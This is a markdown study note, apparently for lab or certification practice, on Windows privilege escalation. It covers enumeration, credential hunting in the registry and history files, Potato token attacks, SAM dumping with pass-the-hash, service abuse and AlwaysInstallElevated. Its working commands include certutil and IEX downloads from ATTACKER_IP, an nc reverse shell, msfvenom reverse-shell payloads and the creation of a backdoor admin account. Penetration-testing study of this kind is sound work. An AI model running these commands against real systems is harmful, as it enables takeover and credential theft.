# 06b — Privilege Escalation (Windows)

Privilege escalation on Windows means moving from a low-privilege user to **SYSTEM** or **Administrator**. The approach mirrors Linux: **enumerate first, exploit second**. Spend a few minutes enumerating properly — one line of `whoami /priv` output often decides the whole box.

Two things worth internalising before you start:

- **SYSTEM is the goal, not Administrator.** SYSTEM is the highest local account. Most Windows privesc chains (Potato attacks, service abuse, `AlwaysInstallElevated`) land you directly on SYSTEM, skipping Administrator entirely.
- **Credential reuse is king.** Windows leaks passwords everywhere — registry, unattend files, PowerShell history, saved credentials. A found password is often faster than any exploit. Always test it everywhere (`runas`, RDP, WinRM, SMB, pass-the-hash).

> **Got a Meterpreter session?** Try `getsystem` first (at the `meterpreter >` prompt, not inside a `shell`) — it often works instantly by abusing named-pipe impersonation. If it fails, run `run post/multi/recon/local_exploit_suggester`. See [[11-CHEATSHEETS/metasploit-post]]. **Linux target?** See [[06a-PRIVESC-LINUX]].

---

## Quick First Pass — run this immediately

Before any heavy tooling, run this block. `whoami /all` alone often ends the box (an enabled `SeImpersonatePrivilege`, or membership in a privileged group). These are fast, quiet, and decide which vector you chase.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
whoami /all                     # THE most important command: privileges + groups.
                                #   SeImpersonate ENABLED → Potato → SYSTEM (done).
                                #   In Administrators / Backup Operators / Server Operators? → fast path.
cmdkey /list                    # saved creds → runas /savecred (no password needed)
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul   # BOTH =1 → MSI as SYSTEM
accesschk.exe -uwcqv %USERNAME% * /accepteula     # services YOU can reconfigure
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"   # unquoted paths?
schtasks /query /fo LIST /v | findstr /i "SYSTEM" # SYSTEM tasks (on a writable script?)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul   # AutoLogon plaintext creds?
systeminfo > C:\Temp\systeminfo.txt               # → feed to WES-NG for missing-patch CVEs
```

Then kick off **winPEAS** for broad coverage and work the manual categories below while it runs — **don't wait for it**. The order of everything after this point: gather (tools + manual enum) → interpret → pick a vector (decision tree) → exploit (Phase 2).

---

## Phase 1 — Enumeration

### Automated Tools (Run First)

Run an automated tool at the start to get broad coverage fast, then follow up with manual checks — **automated tools are not exhaustive** and miss context-specific findings. The right tool depends on what you can actually execute on the target: a compiled `.exe`, a PowerShell script (often blocked by ExecutionPolicy/AMSI), or a `.NET` assembly.

|Tool|Best For|Requirement|
|---|---|---|
|**winPEAS**|Most comprehensive — privileges, services, creds, patches, all in one|`.exe` (or `.bat` version if binaries are blocked)|
|**PowerUp.ps1**|Service misconfigs + built-in auto-exploit functions|PowerShell (may be blocked by ExecutionPolicy / AMSI)|
|**SharpUp**|Same checks as PowerUp when PowerShell is locked down|`.NET` compiled `.exe`|
|**Seatbelt**|Deep host triage / situational awareness (many "safety checks")|`.NET` compiled `.exe`|
|**Watson**|Missing-patch → CVE matching (kernel exploits)|`.NET` compiled `.exe`|
|**WES-NG (wesng)**|Offline missing-patch analysis from `systeminfo` output|Python **on attacker** (nothing runs on target)|
|**PrivescCheck.ps1**|Modern PowerShell alternative to PowerUp, cleaner output|PowerShell|

> **Which to use:** Start with **winPEAS** — it covers the most ground in one run. If binaries are blocked but PowerShell works, use **PowerUp** (it also has functions that _exploit_ what it finds). If PowerShell is locked down, use the compiled **SharpUp**/**Seatbelt**. For kernel exploits specifically, feed `systeminfo` to **WES-NG** on your attacker box — it needs nothing on the target and avoids running anything that could trip AV.

#### winPEAS — Most Common Choice

```powershell
# ── ATTACKER MACHINE — serve winPEAS ─────────────────────────
python3 -m http.server 80

# ── TARGET MACHINE — transfer and run ────────────────────────
# certutil is a signed Microsoft binary — works even when other downloads are blocked
certutil -urlcache -split -f http://ATTACKER_IP/winPEASx64.exe C:\Temp\winpeas.exe
C:\Temp\winpeas.exe                                  # run interactively
C:\Temp\winpeas.exe > C:\Temp\winpeas_output.txt     # save output (colours are lost in file)
C:\Temp\winpeas.exe log                              # keep colours AND save to file

# If .exe execution is blocked (AppLocker etc.) use the .bat version:
certutil -urlcache -split -f http://ATTACKER_IP/winPEAS.bat C:\Temp\winpeas.bat
C:\Temp\winpeas.bat

# Narrow the run to a section if the full output is overwhelming:
C:\Temp\winpeas.exe systeminfo
C:\Temp\winpeas.exe servicesinfo
C:\Temp\winpeas.exe userinfo
```

> winPEAS checks for missing patches, weak service permissions, unquoted paths, `AlwaysInstallElevated`, stored credentials and more in a single pass. Read the colour output (see **Interpreting winPEAS Output** below) — it highlights the high-value findings for you.

#### PowerUp / SharpUp

```powershell
# ── TARGET MACHINE — PowerShell version ──────────────────────
certutil -urlcache -split -f http://ATTACKER_IP/PowerUp.ps1 C:\Temp\PowerUp.ps1

# -ep bypass avoids the ExecutionPolicy restriction (not a security boundary, just a setting)
powershell -ep bypass -c "Import-Module C:\Temp\PowerUp.ps1; Invoke-AllChecks"

# Load without touching disk (avoids AV writing a flagged file):
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/PowerUp.ps1'); Invoke-AllChecks"

# PowerUp doesn't just find issues — it can exploit some automatically:
# Invoke-ServiceAbuse -Name '<vulnservice>'      # adds a user to admins via a weak service
# Write-ServiceBinary -Name '<vulnservice>'      # writes a malicious service binary
```

> **PowerUp is special** because it _acts_ on its findings, not just reports them. `Invoke-AllChecks` enumerates; the `Invoke-*` / `Write-*` functions weaponise. If PowerShell is blocked or AMSI flags the script, switch to the compiled **SharpUp.exe** which runs the same checks as a `.NET` binary.

#### PrivescCheck

A maintained PowerShell alternative to PowerUp — no binary to drop, cleaner output.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
# Bypass ExecutionPolicy for this process only, then dot-source and run
Set-ExecutionPolicy Bypass -Scope Process -Force
. .\PrivescCheck.ps1
Invoke-PrivescCheck                     # add -Extended for more checks, -Report for HTML
```

> `-Scope Process` limits the bypass to the current PowerShell session — it doesn't change machine policy, so it's quieter and reversible. Use this when you can run scripts but not binaries.

#### Seatbelt

```powershell
# ── TARGET MACHINE — compiled .NET assembly ──────────────────
certutil -urlcache -split -f http://ATTACKER_IP/Seatbelt.exe C:\Temp\Seatbelt.exe
C:\Temp\Seatbelt.exe -group=all                  # run every check
C:\Temp\Seatbelt.exe -group=user                 # user-focused triage
C:\Temp\Seatbelt.exe TokenPrivileges Credentials # specific checks only
```

Use Seatbelt when you want a **thorough host triage** — it surfaces stored credentials, browser data, token privileges, and dozens of situational-awareness items winPEAS may not detail. Good as a second pass after winPEAS.

#### Watson & WES-NG — Missing Patches

```powershell
# ── TARGET MACHINE — Watson (.NET, runs on target) ───────────
C:\Temp\Watson.exe        # matches installed KBs against known local-privesc CVEs
```

```bash
# ── ATTACKER MACHINE — WES-NG (nothing runs on target) ───────
# On the TARGET, dump systeminfo to a file and transfer it back:
#   systeminfo > systeminfo.txt
pip install wesng            # or: git clone https://github.com/bitsadmin/wesng
wes.py --update              # pull the latest vulnerability database
wes.py systeminfo.txt        # list missing patches → CVEs → exploits
wes.py systeminfo.txt -i "Elevation of Privilege" --exploits-only   # filter to privesc PoCs
```

> **WES-NG is the safest patch-analysis option** — it runs on your attacker box, so nothing hits the target and there's no AV risk. You just need `systeminfo` output. Watson does the same matching but executes on the target.

#### Metasploit — local_exploit_suggester

```
# ── METERPRETER SESSION ──────────────────────────────────────
run post/multi/recon/local_exploit_suggester
# Lists local exploit modules likely to work against this session's OS/patch level
# See [[11-CHEATSHEETS/metasploit-post]]
```

> **accesschk** (the service-ACL workhorse) is its own tool but is documented in the **LOLBAS & accesschk** reference section below, since it's used across several Phase 2 service vectors rather than as a broad enumerator.

---

### Manual Enumeration

Automated tools give coverage; these manual checks give you the specifics and catch what the tools miss. Work through the four categories — the first (users & privileges) is the one that most often decides the box.

#### Users & Privileges

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────

# Who am I, what privileges and groups do I have? (the single most important command)
whoami /all
whoami /priv         # just privileges
whoami /groups       # just group memberships

# Look for in whoami /priv (only ENABLED ones matter):
# SeImpersonatePrivilege    → Potato attacks (PrintSpoofer, GodPotato) → SYSTEM
# SeAssignPrimaryToken      → Potato attacks
# SeBackupPrivilege         → read any file including the SAM hive
# SeRestorePrivilege        → write any file
# SeTakeOwnershipPrivilege  → take ownership of any file
# SeDebugPrivilege          → debug / inject into any process
# SeLoadDriverPrivilege     → load kernel drivers

# Local users and groups
net user
net user <username>                 # detail on one user — check group membership + last logon
net localgroup
net localgroup administrators       # who is already admin?

# Domain info (if domain-joined — see [[09-ACTIVE-DIRECTORY]] for the AD path)
net user /domain
net group /domain
systeminfo | findstr /i "domain"

# Environment variables — may contain credentials, and PATH hijack opportunities
set
echo %PATH%
```

> **`whoami /priv` is the Windows equivalent of Linux `sudo -l` + `id`** — it tells you instantly whether you have a fast path. `SeImpersonatePrivilege` is present on almost every service account (IIS `iis apppool`, SQL Server) and leads directly to SYSTEM via a Potato attack. Check it before anything else. A privilege shown as _Disabled_ is still abusable — it can be enabled inside an elevated process; the state doesn't block the attack.

#### Operating System

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────

# Full system info — OS version, build, architecture, domain, hotfixes
systeminfo
systeminfo | findstr /i "os name os version system type domain"

# Installed hotfixes — gaps between KBs = unpatched CVEs
wmic qfe get Caption,Description,HotFixID,InstalledOn
wmic qfe list brief | findstr "KB"

# Installed software — vulnerable versions of third-party apps
wmic product get name,version,vendor    # may miss some apps → also check the folders/shortcuts
dir "C:\Program Files"
dir "C:\Program Files (x86)"
# Found a version? Search exploit-db / searchsploit / Google. Third-party software running
# as SYSTEM (a service, an RPC listener) is a common local-privesc path when unpatched.

# Running processes — spot services/apps running as SYSTEM
tasklist /v                         # /v shows the user context per process
Get-Process                         # PowerShell equivalent

# Scheduled tasks — the Windows equivalent of Linux cron
schtasks /query /fo LIST /v
schtasks /query /fo LIST /v | findstr /i "TaskName Run:As Task To Run"
# Look for: tasks running as SYSTEM that execute a script/binary YOU can write to

# Services — target for weak permissions and unquoted paths
sc query state= all
wmic service list brief
Get-Service
```

> **`systeminfo` feeds two things:** the OS build/architecture (needed to pick the right Potato / kernel exploit) and the hotfix list (feed it to WES-NG to find missing-patch CVEs). Grab it early and save it.

#### Network

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────

# Interfaces and IPs — multiple adapters = pivot opportunity
ipconfig /all

# Routing table — what networks can this box reach?
route print
netstat -r

# Listening ports — services only reachable from inside the box
netstat -ano                        # -a all, -n numeric, -o show PID
netstat -ano | findstr "LISTENING"
# Services on 127.0.0.1 aren't reachable externally — but YOU are inside.
# Map a PID back to a process:
tasklist | findstr "<PID>"

# Internal hostnames and DNS — hints at other machines / a domain
type C:\Windows\System32\drivers\etc\hosts
ipconfig /displaydns
nslookup <domain>
arp -a                              # recently contacted hosts = pivot candidates
```

> **Services bound to 127.0.0.1** are your opportunity — an admin panel or database listening only on localhost may have default creds and is unreachable from outside. Port-forward through your session to reach it. See [[08-PIVOTING]].

#### Filesystem & Credentials

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────

# Search for credentials in common locations
dir C:\Users\ /s /b 2>nul | findstr /i "password credential secret"
dir C:\ /s /b 2>nul | findstr /i "unattend web.config .config"

# Unattended install files — frequently contain PLAINTEXT credentials
type C:\Windows\Panther\Unattend.xml 2>nul
type C:\Windows\Panther\Autounattend.xml 2>nul
type C:\Windows\System32\sysprep\sysprep.xml 2>nul
type C:\unattend.xml 2>nul

# Registry — stored credentials
reg query HKLM /f password /t REG_SZ /s 2>nul
reg query HKCU /f password /t REG_SZ /s 2>nul

# PowerShell history — the Windows ~/.bash_history (devs paste passwords here constantly)
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt 2>nul
type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt 2>nul

# Saved credentials
cmdkey /list                        # any entry → runas /savecred (no password needed)

# IIS config — web.config often holds DB connection strings / auth creds in cleartext
type C:\inetpub\wwwroot\web.config 2>nul | findstr /i "connectionString password"
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config 2>nul | findstr /i connectionString

# Software-stored credentials — PuTTY saves proxy creds in the registry in cleartext
reg query HKCU\Software\SimonTatham\PuTTY\Sessions\ /f "Proxy" /s 2>nul
# (SimonTatham is PuTTY's author, not a username.) Any software that "remembers" a
# password — browsers, FTP/SSH/VNC clients, email — has a recoverable store worth checking.

# AlwaysInstallElevated — both keys = 1 means MSI files install as SYSTEM
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul

# Registry AutoLogon — plaintext creds for automatic login
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul
# Look for: AutoAdminLogon, DefaultUsername, DefaultPassword

# SAM/SYSTEM backups left in the open (readable copies = offline hash dump)
dir /s /b C:\ 2>nul | findstr /i "SAM SYSTEM" | findstr /i "backup repair regback"
# C:\Windows\Repair\  and  C:\Windows\System32\config\RegBack\  are classic spots
```

> **`2>nul` is the Windows `2>/dev/null`** — it suppresses "Access is denied" noise so the real hits are visible. Windows hides credentials in far more places than Linux; unattend files, PowerShell history, and the registry are the three highest-yield.

---

### Interpreting winPEAS Output — What to Act On

winPEAS prints a **colour legend at the very start of its run** — read it. The output is long; the skill is knowing which colours are vectors and which are noise. The standard scheme:

|Colour|Meaning|Action|
|---|---|---|
|**Red**|Special permission or a likely misconfiguration|Investigate **first** — this is where vectors live|
|**Green**|A protection is enabled / setting is well-configured|Usually skip — this is telling you something is _secure_|
|**Cyan**|Active users|Context — who exists, who's logged in|
|**Blue**|Disabled users / lower relevance|Note it, move on|
|**Light yellow**|Links, CLSIDs, file paths to follow up|Reference for the exploit step|

> **Priority order:** red highlights → the sections named `Interesting Services`, `Privileges`, `AlwaysInstallElevated`, `Stored Credentials`, and `Missing Patches`. Green is often the trap for beginners — a green line means the setting is _safe_, not that it's exploitable. Work the red items top to bottom against the decision process below.

### Turning a Finding Into an Exploit — Decision Process

This is the bridge from Phase 1 to Phase 2. For each notable finding, ask these questions in order. A "yes" path is your vector — go to the matching section in Phase 2.

**1. Token privileges (`whoami /priv`)**

```
Is a powerful privilege ENABLED?
  → SeImpersonate / SeAssignPrimaryToken → Potato attack (PrintSpoofer/GodPotato) → SYSTEM. DONE.
  → SeBackup / SeRestore   → read/write ANY file → dump SAM+SYSTEM → crack or pass-the-hash.
  → SeTakeOwnership        → take ownership of a SYSTEM file → replace it.
  → SeDebug                → inject into a SYSTEM process (e.g. via mimikatz/Meterpreter migrate).
  → SeLoadDriver           → load a vulnerable signed driver (advanced, rarely needed at eJPT).
```

**2. Group memberships (`whoami /groups`)**

```
Are you in a privileged local group?
  → Administrators      → you're already admin — bypass UAC to get a full-integrity token.
  → Backup Operators    → grants SeBackup → dump the SAM hive → crack/PTH.
  → Server Operators    → can reconfigure services → point one at your payload → SYSTEM.
```

**3. Service misconfigurations (winPEAS "Services" / PowerUp)**

```
Unquoted service path with a space?
  → Is a directory earlier in the path writable? (accesschk / icacls)
      → Yes: drop a matching .exe → restart service → SYSTEM. DONE.
Weak service permissions (SERVICE_CHANGE_CONFIG)?
  → Can you restart the service (or will the box reboot)?
      → Yes: sc config binPath= your payload → restart → SYSTEM. DONE.
Writable service binary itself?
  → Yes: overwrite the .exe → restart → SYSTEM. DONE.
```

**4. AlwaysInstallElevated (both registry keys = 1)**

```
Are BOTH HKCU and HKLM keys set to 1?
  → Yes: craft a malicious MSI (msfvenom) → msiexec → SYSTEM. DONE.
  → Only one key set = NOT a vector, move on.
```

**5. Stored / found credentials**

```
cmdkey /list shows saved creds?            → runas /savecred → run as that user.
Password in registry / unattend / history? → reuse it: runas, RDP, WinRM, SMB, PTH.
Registry AutoLogon (DefaultPassword)?      → plaintext creds → reuse everywhere.
```

**6. Scheduled tasks (`schtasks /query /fo LIST /v`)**

```
A task runs as SYSTEM and executes a script/binary you can write to?
  → Yes: append/replace a payload → wait for the trigger → SYSTEM. DONE.
```

**7. Missing patches (`systeminfo` → WES-NG / Watson)**

```
Is a local-privilege-escalation CVE flagged for this patch level?
  → Yes: confirm OS build + architecture match → run it — but LAST, after 1–6,
    since kernel exploits can crash the box.
```

### The Core Question for Any Finding

> **"Does this let me run a command, read a file, or write a file as SYSTEM or Administrator — and can I actually satisfy its requirements?"**

A finding is only a vector if you can _act_ on it:

- An unquoted service path where **no directory in the path is writable** → **not a vector, move on**
- A weak service config where you **can't restart the service** and no reboot is coming → **not a vector, move on**
- `SeImpersonatePrivilege` present but the **Potato binary is blocked by AV** → try a `.NET` variant (GodPotato) or another vector
- A missing-patch CVE that needs a **specific build/architecture you don't have** → **move on**

Don't sink time into a finding you can't action. Work the red winPEAS highlights top to bottom, test each against the questions above, and move on the moment a requirement isn't satisfiable.

---

## LOLBAS & accesschk — Reference Toolkit

Windows has no single GTFOBins-style "SUID → shell" table, because it escalates through **tokens and services** rather than setuid binaries. But two references do the equivalent job.

### LOLBAS — `lolbas-project.github.io`

**Living Off The Land Binaries And Scripts** — signed Microsoft binaries abused to download, execute, or bypass application whitelisting (AppLocker/WDAC). This is the Windows sibling to GTFOBins. It won't usually hand you SYSTEM directly, but it's how you get tools _onto_ a locked-down box and _run_ them.

|Binary|Use|
|---|---|
|`certutil`|Download files (`-urlcache -split -f`) — works when other downloads are blocked|
|`bitsadmin`|Download files via BITS|
|`regsvr32`|Execute a remote `.sct` scriptlet (AppLocker bypass)|
|`mshta`|Execute remote HTA / JScript|
|`rundll32`|Execute DLLs and JScript|
|`msbuild`|Compile + run inline C# (AppLocker bypass)|
|`InstallUtil`|Execute code via a `.NET` installer method|
|`wmic`|Execute processes, query services and patches|

```powershell
# ── TARGET MACHINE — download with a signed binary (bypasses many blocks) ──
certutil -urlcache -split -f http://ATTACKER_IP/nc.exe C:\Temp\nc.exe
bitsadmin /transfer job http://ATTACKER_IP/nc.exe C:\Temp\nc.exe
```

### accesschk — Service ACL Checker

The workhorse for **service-based privesc**. It answers "which services can my user reconfigure?" — the question behind the two most common Windows service vectors (weak permissions, unquoted paths).

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
accesschk.exe -uwcqv "Users" * /accepteula          # services the Users group can modify
accesschk.exe -uwcqv "Everyone" * /accepteula        # services Everyone can modify
accesschk.exe -uwcqv %USERNAME% * /accepteula        # services YOUR user can modify
accesschk.exe -uwcqv <servicename> /accepteula       # ACL of one specific service
accesschk.exe -qlc <servicename>                     # dump ONE service's full DACL
# SERVICE_CHANGE_CONFIG or SERVICE_ALL_ACCESS in the output = exploitable (see Phase 2)
```

---

## Phase 2 — Exploitation Vectors

### Token Impersonation (Potato Attacks)

The most common Windows privesc at eJPT. When your account holds **`SeImpersonatePrivilege`** or **`SeAssignPrimaryTokenPrivilege`** (nearly all service accounts do — IIS `iis apppool`, `mssql`, `local service`, `network service`), you can trick a SYSTEM process into authenticating to you, capture its token, and impersonate it. The result is a SYSTEM shell.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────

# 1. Confirm you have the privilege (must be ENABLED)
whoami /priv | findstr /i "Impersonate AssignPrimaryToken"

# 2. Pick the right Potato for the OS (see table), transfer it, run it
PrintSpoofer.exe -i -c cmd                 # interactive SYSTEM shell
PrintSpoofer.exe -c "whoami"               # run one command as SYSTEM

GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c net user hacker Password123! /add && net localgroup administrators hacker /add"

JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -t * -c {CLSID}
```

**Which Potato for which target:**

|Potato|Works On|Requires|
|---|---|---|
|**PrintSpoofer**|Win10 / Server 2016–2019|`SeImpersonate`; Print Spooler service running|
|**GodPotato**|Win8–11 / Server 2012–2022|`SeImpersonate`; `.NET` installed|
|**JuicyPotato**|≤ Server 2016 / Win10 1803|`SeImpersonate` or `SeAssignPrimaryToken`; a valid **CLSID** for the OS|
|**RoguePotato**|Win10 / Server 2019 (post-JuicyPotato patch)|`SeImpersonate`; a redirector reachable on port 135|
|**RogueWinRM**|Win10 / Server 2019 (esp. IIS/web-shell foothold)|`SeImpersonate`; **WinRM port 5985 must be free**|
|**SweetPotato**|Broad (bundles several techniques)|`SeImpersonate`|

```powershell
# ── TARGET MACHINE — RogueWinRM (great from an IIS web shell) ─
# Mechanism: starting the BITS service auto-connects to port 5985 as SYSTEM.
# If WinRM isn't already using 5985, you stand up a fake one and catch that SYSTEM auth.
RogueWinRM.exe -p "C:\Temp\nc64.exe" -a "-e cmd.exe ATTACKER_IP 4442"
# -p = program to run, -a = its arguments. May take ~2 min while BITS cycles.
```

> **Decision logic:** modern box (2019/2022, Win10/11) → **PrintSpoofer** or **GodPotato** first. Older box (≤2016) → **JuicyPotato** (but you'll need to look up a working CLSID for that exact OS build). If the spooler is disabled, PrintSpoofer won't fire — switch to GodPotato. On an **IIS/web-shell foothold** where 5985 is free, **RogueWinRM** is reliable. .NET version matters for GodPotato — if `GodPotato-NET4.exe` errors on the runtime, try the `-NET35` build.

> **[FIELD NOTE] `getsystem` and why your privileges "suddenly" change.** In a Meterpreter session, `getsystem` (run at the `meterpreter >` prompt — **not** inside a `shell`, where it's an unknown command) tries several of these impersonation techniques automatically. When it succeeds it swaps the _session's_ token for a SYSTEM one, and **every `shell` or process you spawn afterward inherits that SYSTEM token.** So a second `whoami /priv` showing the full ~30-privilege SYSTEM set (SeDebug, SeTcb, SeRestore, SeTakeOwnership…) where the first showed only a handful means the elevation already happened — you're SYSTEM, confirm with `whoami` (→ `nt authority\system`) and just read the flags. Note too that SQL Server / IIS service accounts often carry a big privilege set _by design_, so a rich `whoami /priv` isn't always proof of SYSTEM — `whoami` is the definitive check.

### Abusing Other Privileges (SeBackup / SeRestore / SeTakeOwnership)

Potato attacks handle `SeImpersonate`, but `whoami /priv` may reveal other abusable privileges. The reference list of what each one grants is the **Priv2Admin** project (`github.com/gtworek/Priv2Admin`). The three you'll meet most at eJPT:

**`SeBackupPrivilege` / `SeRestorePrivilege`** — read/write _any_ file on the system, ignoring its DACL (intended for backup software). Common on the **Backup Operators** group. Use it to copy the SAM and SYSTEM registry hives, then extract the local Administrator hash offline.

```powershell
# ── TARGET MACHINE (elevated console — "Run as administrator") ─
whoami /priv | findstr /i "Backup Restore"          # confirm the privileges are present

reg save hklm\system C:\Temp\system.hive            # SeBackup lets you read protected hives
reg save hklm\sam    C:\Temp\sam.hive
# Transfer both hives to the attacker (SMB / certutil upload / evil-winrm download).
```

```bash
# ── ATTACKER MACHINE — extract hashes, then pass-the-hash ────
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
# → Administrator:500:aad3b...:<NT hash>:::
impacket-psexec -hashes :<NT_hash> administrator@<target>     # SYSTEM shell, no cracking
```

**`SeTakeOwnershipPrivilege`** — take ownership of any object, then grant yourself full control and replace it. The classic target is a binary that runs as SYSTEM — e.g. swap an **accessibility binary** (`utilman.exe` / `sethc.exe`) for `cmd.exe`, then trigger it from the lock screen.

```powershell
# ── TARGET MACHINE (elevated console) ─────────────────────────
takeown /f C:\Windows\System32\Utilman.exe               # become the owner
icacls  C:\Windows\System32\Utilman.exe /grant <user>:F  # grant yourself full control
copy C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe /y   # replace it
# Lock the screen (Win+L) → click "Ease of Access" → cmd.exe opens as SYSTEM.
# (sethc.exe works the same way, triggered by pressing Shift 5× — "sticky keys".)
```

> **These are token privileges, like SeImpersonate — check `whoami /priv` for them.** SeBackup/SeRestore → dump the SAM and pass-the-hash. SeTakeOwnership → hijack a SYSTEM-run binary. If a privilege is present but _Disabled_, it can still be enabled within an elevated process — the state doesn't block abuse.

### Unquoted Service Paths

When a service's binary path contains **spaces and is not wrapped in quotes**, Windows doesn't know where the executable name ends, so it tries each space-delimited fragment in turn — appending `.exe`. If you can write an executable into an earlier fragment's directory, Windows runs _yours_ with the service's privileges (often SYSTEM).

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────

# 1. Find auto-start services whose path is unquoted and outside C:\Windows
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
# PowerShell alternative (cleaner):
# Get-CimInstance Win32_Service | Where-Object { $_.PathName -notmatch '^"' -and $_.PathName -match ' ' } | Select Name,PathName,StartMode

# Example vulnerable path:
#   C:\Program Files\Some Service\service.exe
# Windows tries, in order:
#   C:\Program.exe
#   C:\Program Files\Some.exe    ← if you can write here, you win
#   C:\Program Files\Some Service\service.exe

# 2. Confirm you can write to an earlier directory
icacls "C:\Program Files\Some"
accesschk.exe -uwdq "C:\Program Files\" /accepteula     # -d checks directory write access

# 3. Drop a malicious binary named to match the fragment (here: Some.exe)
# ── ATTACKER MACHINE — build the payload (note: exe-service, not plain exe) ──
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe-service -o Some.exe
#   (see [[11-CHEATSHEETS/metasploit-msfvenom]])

# 4. Place it, then restart the service (or wait for a reboot)
sc stop <servicename>
sc start <servicename>
# Your Some.exe executes as the service account (often SYSTEM)
```

> **Requirements to satisfy:** a writable directory earlier in the path **and** the ability to restart the service (or a pending reboot). Miss either and it's not a vector. `SYSTEM`-owned services are the prize — check `sc qc <servicename>` for `SERVICE_START_NAME : LocalSystem`.

> **Payload format matters for services: use `-f exe-service`, not `-f exe`.** The SCM expects a service binary to report back to it; a plain `exe` starts, fails to check in, and Windows kills it (error 1053) — your shell may fire once but the service errors out. `exe-service` wraps the payload so it behaves as a proper service. This applies to **every** service vector below (writable binary, weak permissions).

### Weak Service Permissions

Even with a properly quoted path, a service is exploitable if your user can **reconfigure it** (`SERVICE_CHANGE_CONFIG`). You point its binary path at your payload and restart it.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────

# 1. Find services you can modify
accesschk.exe -uwcqv "Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -qlc <servicename>            # dump ONE service's full DACL to confirm
# SERVICE_CHANGE_CONFIG or SERVICE_ALL_ACCESS = exploitable

# 2. Check the current config (and whether YOU can start/stop it)
sc qc <servicename>

# 3. Repoint the binary path AND the run-as account.
#    Point obj= at LocalSystem — the highest-privileged account — for a SYSTEM shell.
sc config <servicename> binPath= "C:\Temp\rev-svc.exe" obj= LocalSystem
#    Spaces AFTER each "=" are REQUIRED by sc.exe. Or run a one-liner directly:
sc config <servicename> binPath= "cmd /c net localgroup administrators <user> /add"

# 4. Restart to trigger it
sc stop <servicename>
sc start <servicename>
# (A cmd one-liner "fails" to start as a service — but the command still runs.)

net localgroup administrators           # confirm you were added
```

> **The subtle requirement is restart rights.** `SERVICE_CHANGE_CONFIG` lets you change the path, but you also need `SERVICE_START`/`SERVICE_STOP` (or a reboot) to execute it. `accesschk` shows both. PowerUp automates the whole thing with `Invoke-ServiceAbuse -Name '<service>'`.

> **`sc` vs `sc.exe` in PowerShell** — in a PowerShell prompt `sc` is an alias for `Set-Content`, so service commands silently do the wrong thing. Always type **`sc.exe`** in PowerShell (in `cmd.exe`, plain `sc` is fine).

### Writable Service Binary

If the service `.exe` file itself is writable by your user, skip reconfiguration entirely — just overwrite the binary.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
# payload.exe built with:  msfvenom ... -f exe-service -o payload.exe
sc qc <servicename>                                   # note the BINARY_PATH_NAME
icacls "C:\Path\To\service.exe"                       # (F)/(M)/(W) for your user = writable
move "C:\Path\To\service.exe" "C:\Path\To\service.exe.bak"   # keep a backup to restore later
copy /y C:\Temp\payload.exe "C:\Path\To\service.exe"  # drop your payload in its place
icacls "C:\Path\To\service.exe" /grant Everyone:F     # ensure the service account can run it
sc stop <servicename> && sc start <servicename>       # runs as the service account
```

### AlwaysInstallElevated

A policy misconfiguration: if **both** the HKCU and HKLM `AlwaysInstallElevated` keys are `1`, any MSI package installs with **SYSTEM** privileges — even when launched by a low-privilege user.

```powershell
# ── TARGET MACHINE — verify BOTH keys are 1 ──────────────────
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Only exploitable if BOTH return 0x1. One key alone does nothing.

# ── ATTACKER MACHINE — build a malicious MSI ─────────────────
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f msi -o malicious.msi
# start a listener / handler first — see [[11-CHEATSHEETS/shells]]

# ── TARGET MACHINE — install it silently → runs as SYSTEM ────
certutil -urlcache -split -f http://ATTACKER_IP/malicious.msi C:\Temp\malicious.msi
msiexec /quiet /qn /i C:\Temp\malicious.msi
```

### Saved Credentials

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
cmdkey /list                                          # list stored credentials
# If an entry exists you can run commands AS that user WITHOUT knowing the password:
runas /savecred /user:DOMAIN\Administrator "cmd.exe /c whoami > C:\Temp\out.txt"
runas /savecred /user:Administrator cmd.exe           # interactive shell as that user
```

> A single stored credential is one of the fastest wins on Windows — no exploit, no payload. Always run `cmdkey /list` early.

### Registry AutoLogon Credentials

Machines configured for automatic login store the password **in plaintext** in the registry.

```powershell
# ── TARGET MACHINE ────────────────────────────────────────────
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
# Look for: DefaultUsername + DefaultPassword (plaintext)
